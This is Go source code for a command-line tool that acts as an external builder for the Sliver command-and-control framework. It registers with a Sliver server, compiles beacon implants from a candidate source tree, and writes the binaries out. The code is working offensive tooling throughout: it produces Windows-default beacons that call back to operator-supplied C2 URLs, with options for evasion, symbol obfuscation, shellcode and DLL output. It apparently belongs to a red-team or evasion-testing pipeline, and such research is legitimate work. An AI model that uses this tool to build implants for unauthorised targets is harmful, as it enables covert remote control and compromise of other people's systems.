// Command sliver_builder is compiled inside a Sliver candidate source tree and
// acts as a one-shot Sliver external builder.
//
// It registers itself with a running Sliver server, asks the server to
// provision an implant build, compiles the implant locally using the candidate
// tree's embedded implant source, uploads the artifact to the server, and
// writes the resulting beacon executable to --out.
//
// The source file is copied by plugin/sliver/agent_compile.py into the
// candidate tree (under the git-ignored dist/ directory) and built with the
// server go_sqlite build tag.
package main

import (
	"context"
	"errors"
	"flag"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	clientassets "github.com/bishopfox/sliver/client/assets"
	consts "github.com/bishopfox/sliver/client/constants"
	"github.com/bishopfox/sliver/client/transport"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/server/encoders"
	"github.com/bishopfox/sliver/server/generate"
)

const (
	defaultBeaconSeconds = 60
	defaultJitterSeconds = 30
	defaultTemplateName  = "sliver"
	minBeaconInterval    = 5 * time.Second
)

type options struct {
	configPath  string
	outPath     string
	name        string
	builderName string
	goos        string
	goarch      string
	httpC2      string
	c2Profile   string
	format      string
	strategy    string
	exports     string
	interval    time.Duration
	jitter      time.Duration
	reconnect   int64
	pollTimeout int64
	maxErrors   uint32
	debug       bool
	evasion     bool
	skipSymbols bool
	netGo       bool
	timeout     time.Duration
}

type buildResult struct {
	buildID  string
	filePath string
	err      error
}

func main() {
	if err := run(os.Args[1:]); err != nil {
		fmt.Fprintf(os.Stderr, "sliver-build: error: %v\n", err)
		os.Exit(1)
	}
}

func run(argv []string) error {
	opts, err := parseFlags(argv)
	if err != nil {
		return err
	}
	return execute(opts)
}

func parseFlags(argv []string) (*options, error) {
	fs := flag.NewFlagSet("sliver-build", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)

	var (
		days        = fs.Int64("days", 0, "beacon interval days")
		hours       = fs.Int64("hours", 0, "beacon interval hours")
		minutes     = fs.Int64("minutes", 0, "beacon interval minutes")
		seconds     = fs.Int64("seconds", defaultBeaconSeconds, "beacon interval seconds")
		jitter      = fs.Int64("jitter", defaultJitterSeconds, "beacon jitter in seconds")
		configPath  = fs.String("config", "", "Sliver operator config (JSON)")
		outPath     = fs.String("out", "", "output beacon path")
		name        = fs.String("name", "", "implant name (default: server codename)")
		builderName = fs.String("builder-name", "", "external builder name (default: mutagen-<pid>)")
		goos        = fs.String("os", "windows", "target operating system")
		goarch      = fs.String("arch", "amd64", "target architecture")
		httpC2      = fs.String("http", "", "HTTP(S) C2 URL(s), comma separated")
		c2Profile   = fs.String("c2profile", consts.DefaultC2Profile, "HTTP C2 profile name")
		format      = fs.String("format", "exe", "output format: exe, service, shared, archive, shellcode")
		strategy    = fs.String("strategy", "", "connection strategy (r, rd, s)")
		exports     = fs.String("exports", "StartW,VoidFunc,DllInstall,DllRegisterServer,DllUnregisterServer", "comma separated exports")
		reconnect   = fs.Int64("reconnect", 60, "reconnect interval in seconds")
		pollTimeout = fs.Int64("poll-timeout", 360, "long poll timeout in seconds")
		maxErrors   = fs.Uint("max-errors", 1000, "max connection errors")
		debug       = fs.Bool("debug", false, "enable debug features")
		evasion     = fs.Bool("evasion", false, "enable evasion features")
		skipSymbols = fs.Bool("skip-symbols", false, "skip symbol obfuscation")
		netGo       = fs.Bool("netgo", false, "force netgo")
		timeout     = fs.Duration("timeout", 900*time.Second, "overall build timeout")
	)
	if err := fs.Parse(argv); err != nil {
		return nil, err
	}
	if fs.NArg() != 0 {
		return nil, fmt.Errorf("unexpected positional arguments: %v", fs.Args())
	}
	if strings.TrimSpace(*configPath) == "" {
		return nil, errors.New("--config is required")
	}
	if strings.TrimSpace(*outPath) == "" {
		return nil, errors.New("--out is required")
	}
	if strings.TrimSpace(*httpC2) == "" {
		return nil, errors.New("--http is required")
	}

	interval := time.Duration(*days)*24*time.Hour +
		time.Duration(*hours)*time.Hour +
		time.Duration(*minutes)*time.Minute +
		time.Duration(*seconds)*time.Second
	if interval < minBeaconInterval {
		return nil, fmt.Errorf("beacon interval must be %s or greater", minBeaconInterval)
	}
	if *jitter < 0 {
		return nil, errors.New("jitter must be 0 or greater")
	}
	if uint64(*maxErrors) > uint64(^uint32(0)) {
		return nil, errors.New("max-errors is too large")
	}
	if strings.TrimSpace(*builderName) == "" {
		*builderName = fmt.Sprintf("mutagen-%d", os.Getpid())
	}
	if strings.Contains(*builderName, ":") {
		return nil, errors.New("builder-name cannot contain ':'")
	}

	return &options{
		configPath:  strings.TrimSpace(*configPath),
		outPath:     strings.TrimSpace(*outPath),
		name:        strings.TrimSpace(*name),
		builderName: strings.TrimSpace(*builderName),
		goos:        normalizeOS(*goos),
		goarch:      normalizeArch(*goarch),
		httpC2:      strings.TrimSpace(*httpC2),
		c2Profile:   strings.TrimSpace(*c2Profile),
		format:      strings.ToLower(strings.TrimSpace(*format)),
		strategy:    strings.TrimSpace(*strategy),
		exports:     strings.TrimSpace(*exports),
		interval:    interval,
		jitter:      time.Duration(*jitter) * time.Second,
		reconnect:   *reconnect,
		pollTimeout: *pollTimeout,
		maxErrors:   uint32(*maxErrors),
		debug:       *debug,
		evasion:     *evasion,
		skipSymbols: *skipSymbols,
		netGo:       *netGo,
		timeout:     *timeout,
	}, nil
}

func normalizeOS(value string) string {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "darwin", "mac", "macos", "osx":
		return "darwin"
	case "windows", "win":
		return "windows"
	case "linux", "lin":
		return "linux"
	default:
		return strings.ToLower(strings.TrimSpace(value))
	}
}

func normalizeArch(value string) string {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "amd64", "x64":
		return "amd64"
	case "386", "x86":
		return "386"
	case "arm64", "aarch64":
		return "arm64"
	default:
		return strings.ToLower(strings.TrimSpace(value))
	}
}

func makeImplantConfig(opts *options) (*clientpb.ImplantConfig, error) {
	c2s, err := parseHTTPC2(opts.httpC2)
	if err != nil {
		return nil, err
	}

	var format clientpb.OutputFormat
	var isSharedLib, isService, isShellcode bool
	switch opts.format {
	case "", "exe", "executable":
		format = clientpb.OutputFormat_EXECUTABLE
	case "service":
		format = clientpb.OutputFormat_SERVICE
		isService = true
	case "shared", "shared-lib", "dll":
		format = clientpb.OutputFormat_SHARED_LIB
		isSharedLib = true
	case "archive", "go-archive":
		format = clientpb.OutputFormat_GO_ARCHIVE
		isSharedLib = true
	case "shellcode", "bin":
		format = clientpb.OutputFormat_SHELLCODE
		isShellcode = true
	default:
		return nil, fmt.Errorf("unsupported format: %s", opts.format)
	}

	symbolObfuscation := !opts.skipSymbols
	if opts.debug {
		symbolObfuscation = false
	}
	var exports []string
	for _, item := range strings.Split(opts.exports, ",") {
		item = strings.TrimSpace(item)
		if item != "" {
			exports = append(exports, item)
		}
	}
	if len(exports) == 0 {
		exports = []string{"StartW"}
	}

	return &clientpb.ImplantConfig{
		IsBeacon:            true,
		BeaconInterval:      int64(opts.interval),
		BeaconJitter:        int64(opts.jitter),
		GOOS:                opts.goos,
		GOARCH:              opts.goarch,
		Debug:               opts.debug,
		Evasion:             opts.evasion,
		ObfuscateSymbols:    symbolObfuscation,
		TemplateName:        defaultTemplateName,
		IncludeHTTP:         len(c2s) > 0,
		C2:                  c2s,
		Format:              format,
		IsSharedLib:         isSharedLib,
		IsService:           isService,
		IsShellcode:         isShellcode,
		Exports:             exports,
		ConnectionStrategy:  opts.strategy,
		ReconnectInterval:   opts.reconnect * int64(time.Second),
		PollTimeout:         opts.pollTimeout * int64(time.Second),
		MaxConnectionErrors: opts.maxErrors,
		HTTPC2ConfigName:    opts.c2Profile,
		NetGoEnabled:        opts.netGo,
	}, nil
}

// parseHTTPC2 mirrors the Sliver client's HTTP C2 parsing: bare host:port
// values default to https:// (the implant's force-http option can downgrade
// the request at runtime).
func parseHTTPC2(raw string) ([]*clientpb.ImplantC2, error) {
	if strings.TrimSpace(raw) == "" {
		return nil, nil
	}
	c2s := make([]*clientpb.ImplantC2, 0)
	for index, entry := range strings.Split(raw, ",") {
		arg := strings.TrimSpace(entry)
		if arg == "" {
			continue
		}
		value := arg
		if !strings.HasPrefix(strings.ToLower(value), "http://") && !strings.HasPrefix(strings.ToLower(value), "https://") {
			value = "https://" + value
		}
		uri, err := url.Parse(value)
		if err != nil {
			return nil, fmt.Errorf("invalid HTTP C2 URL %q: %w", arg, err)
		}
		if uri.Scheme != "http" && uri.Scheme != "https" {
			return nil, fmt.Errorf("invalid http(s) scheme: %s", uri.Scheme)
		}
		uri.Path = strings.TrimSuffix(uri.Path, "/")
		c2s = append(c2s, &clientpb.ImplantC2{
			Priority: uint32(index),
			URL:      uri.String(),
		})
	}
	return c2s, nil
}

func execute(opts *options) error {
	cfg, err := clientassets.ReadConfig(opts.configPath)
	if err != nil {
		return fmt.Errorf("read operator config %s: %w", opts.configPath, err)
	}
	implantConfig, err := makeImplantConfig(opts)
	if err != nil {
		return err
	}

	ctx, cancel := context.WithTimeout(context.Background(), opts.timeout)
	defer cancel()

	rpc, conn, err := transport.MTLSConnect(cfg)
	if err != nil {
		return fmt.Errorf("connect to Sliver server %s:%d: %w", cfg.LHost, cfg.LPort, err)
	}
	defer conn.Close()

	streamCtx, streamCancel := context.WithCancel(ctx)
	defer streamCancel()

	builder := &clientpb.Builder{
		Name:           opts.builderName,
		GOOS:           runtime.GOOS,
		GOARCH:         runtime.GOARCH,
		Templates:      []string{defaultTemplateName},
		Targets:        generate.GetCompilerTargets(),
		CrossCompilers: generate.GetCrossCompilers(),
	}

	stream, err := rpc.BuilderRegister(streamCtx, builder)
	if err != nil {
		return fmt.Errorf("register external builder %s: %w", builder.Name, err)
	}

	buildDone := make(chan buildResult, 1)
	streamErr := make(chan error, 1)
	go func() {
		for {
			event, err := stream.Recv()
			if err != nil {
				select {
				case streamErr <- err:
				default:
				}
				return
			}
			if event.EventType != consts.ExternalBuildEvent {
				continue
			}
			builderName, buildID, err := splitBuildEventData(event.Data)
			if err != nil || builderName != builder.Name {
				continue
			}
			go func(buildID string) {
				path, err := handleBuild(ctx, rpc, builder.Name, buildID)
				buildDone <- buildResult{buildID: buildID, filePath: path, err: err}
			}(buildID)
		}
	}()

	if err := waitForRegisteredBuilder(ctx, rpc, builder.Name, 15*time.Second); err != nil {
		select {
		case serr := <-streamErr:
			return fmt.Errorf("register external builder %s: %w", builder.Name, serr)
		default:
		}
		return err
	}

	externalConfig, err := rpc.GenerateExternal(ctx, &clientpb.ExternalGenerateReq{
		Name:        opts.name,
		Config:      implantConfig,
		BuilderName: builder.Name,
	})
	if err != nil {
		return fmt.Errorf("generate external implant: %w", err)
	}
	if externalConfig == nil || externalConfig.Build == nil {
		return errors.New("server returned an empty external implant config")
	}
	expectedBuildID := externalConfig.Build.ID
	fmt.Fprintf(os.Stderr, "[*] external build %s requested from %s\n", expectedBuildID, builder.Name)

	select {
	case result := <-buildDone:
		if result.err != nil {
			return result.err
		}
		if result.buildID != expectedBuildID {
			return fmt.Errorf("builder produced build %s, expected %s", result.buildID, expectedBuildID)
		}
		outPath := opts.outPath
		if !filepath.IsAbs(outPath) {
			abs, err := filepath.Abs(outPath)
			if err == nil {
				outPath = abs
			}
		}
		if err := os.MkdirAll(filepath.Dir(outPath), 0o755); err != nil {
			return fmt.Errorf("create output directory: %w", err)
		}
		data, err := os.ReadFile(result.filePath)
		if err != nil {
			return fmt.Errorf("read built implant %s: %w", result.filePath, err)
		}
		if len(data) == 0 {
			return errors.New("builder produced an empty implant")
		}
		if err := os.WriteFile(outPath, data, 0o700); err != nil {
			return fmt.Errorf("write %s: %w", outPath, err)
		}
		fmt.Fprintf(os.Stderr, "[+] implant %s written to %s (%d bytes)\n", externalConfig.Build.Name, outPath, len(data))
		fmt.Println(outPath)
		return nil
	case err := <-streamErr:
		return fmt.Errorf("builder event stream closed: %w", err)
	case <-ctx.Done():
		return fmt.Errorf("timed out waiting for external build %s: %w", expectedBuildID, ctx.Err())
	}
}

func splitBuildEventData(data []byte) (string, string, error) {
	payload := strings.TrimSpace(string(data))
	parts := strings.Split(payload, ":")
	if len(parts) < 2 {
		return "", "", errors.New("invalid external build event data")
	}
	buildID := strings.TrimSpace(parts[len(parts)-1])
	builderName := strings.TrimSpace(strings.Join(parts[:len(parts)-1], ":"))
	if builderName == "" || buildID == "" {
		return "", "", errors.New("invalid external build event data")
	}
	return builderName, buildID, nil
}

func waitForRegisteredBuilder(ctx context.Context, rpcClient rpcpb.SliverRPCClient, builderName string, timeout time.Duration) error {
	deadline := time.Now().Add(timeout)
	for {
		callCtx, cancel := context.WithTimeout(ctx, 5*time.Second)
		builders, err := rpcClient.Builders(callCtx, &commonpb.Empty{})
		cancel()
		if err == nil && builders != nil {
			for _, b := range builders.Builders {
				if b.GetName() == builderName {
					fmt.Fprintf(os.Stderr, "[*] registered external builder %s\n", builderName)
					return nil
				}
			}
		}
		if time.Now().After(deadline) {
			if err != nil {
				return fmt.Errorf("wait for builder %s registration: %w", builderName, err)
			}
			return fmt.Errorf("timed out waiting for builder %s registration", builderName)
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(100 * time.Millisecond):
		}
	}
}

func handleBuild(ctx context.Context, rpcClient rpcpb.SliverRPCClient, builderName, buildID string) (string, error) {
	buildCtx, cancel := context.WithTimeout(ctx, 15*time.Minute)
	defer cancel()

	fail := func(err error) (string, error) {
		fmt.Fprintf(os.Stderr, "[-] build %s failed: %v\n", buildID, err)
		_, _ = rpcClient.BuilderTrigger(buildCtx, &clientpb.Event{
			EventType: consts.ExternalBuildFailedEvent,
			Data:      []byte(fmt.Sprintf("%s:%s", buildID, err.Error())),
		})
		return "", err
	}

	externalConfig, err := rpcClient.GenerateExternalGetBuildConfig(buildCtx, &clientpb.ImplantBuild{
		ID:   buildID,
		Name: builderName,
	})
	if err != nil {
		return fail(fmt.Errorf("fetch build config: %w", err))
	}
	if externalConfig == nil || externalConfig.Build == nil || externalConfig.Config == nil {
		return fail(errors.New("server returned an empty build config"))
	}

	_, _ = rpcClient.BuilderTrigger(buildCtx, &clientpb.Event{
		EventType: consts.AcknowledgeBuildEvent,
		Data:      []byte(buildID),
	})

	encoders.Base32EncoderID = externalConfig.Encoders["base32"]
	encoders.Base58EncoderID = externalConfig.Encoders["base58"]
	encoders.Base64EncoderID = externalConfig.Encoders["base64"]
	encoders.EnglishEncoderID = externalConfig.Encoders["english"]
	encoders.GzipEncoderID = externalConfig.Encoders["gzip"]
	encoders.HexEncoderID = externalConfig.Encoders["hex"]
	encoders.PNGEncoderID = externalConfig.Encoders["png"]

	var httpC2Implant *clientpb.HTTPC2ImplantConfig
	if externalConfig.HTTPC2 != nil {
		httpC2Implant = externalConfig.HTTPC2.ImplantConfig
	}
	cfg := externalConfig.Config
	fmt.Fprintf(os.Stderr, "[*] compiling %s/%s %s implant %s from candidate source\n",
		cfg.GOOS, cfg.GOARCH, cfg.Format.String(), externalConfig.Build.Name)

	var fPath string
	switch cfg.Format {
	case clientpb.OutputFormat_SERVICE, clientpb.OutputFormat_EXECUTABLE:
		fPath, err = generate.SliverExecutable(externalConfig.Build.Name, externalConfig.Build, cfg, httpC2Implant)
	case clientpb.OutputFormat_SHARED_LIB:
		fPath, err = generate.SliverSharedLibrary(externalConfig.Build.Name, externalConfig.Build, cfg, httpC2Implant)
	case clientpb.OutputFormat_GO_ARCHIVE:
		fPath, err = generate.SliverArchive(externalConfig.Build.Name, externalConfig.Build, cfg, httpC2Implant)
	case clientpb.OutputFormat_SHELLCODE:
		fPath, err = generate.SliverShellcode(externalConfig.Build.Name, externalConfig.Build, cfg, httpC2Implant)
	default:
		return fail(fmt.Errorf("invalid output format: %s", cfg.Format))
	}
	if err != nil {
		return fail(fmt.Errorf("compile implant: %w", err))
	}

	data, err := os.ReadFile(fPath)
	if err != nil {
		return fail(fmt.Errorf("read compiled implant: %w", err))
	}
	fileName := filepath.Base(externalConfig.Build.Name) + cfg.Extension
	if _, err := rpcClient.GenerateExternalSaveBuild(buildCtx, &clientpb.ExternalImplantBinary{
		Name:           builderName,
		ImplantBuildID: externalConfig.Build.ID,
		File: &commonpb.File{
			Name: fileName,
			Data: data,
		},
	}); err != nil {
		return fail(fmt.Errorf("upload implant build: %w", err))
	}
	if _, err := rpcClient.BuilderTrigger(buildCtx, &clientpb.Event{
		EventType: consts.ExternalBuildCompletedEvent,
		Data:      []byte(fmt.Sprintf("%s:%s", externalConfig.Build.ID, externalConfig.Build.Name)),
	}); err != nil {
		return fail(fmt.Errorf("report build completion: %w", err))
	}
	fmt.Fprintf(os.Stderr, "[+] build %s complete (%d bytes)\n", externalConfig.Build.Name, len(data))
	return fPath, nil
}
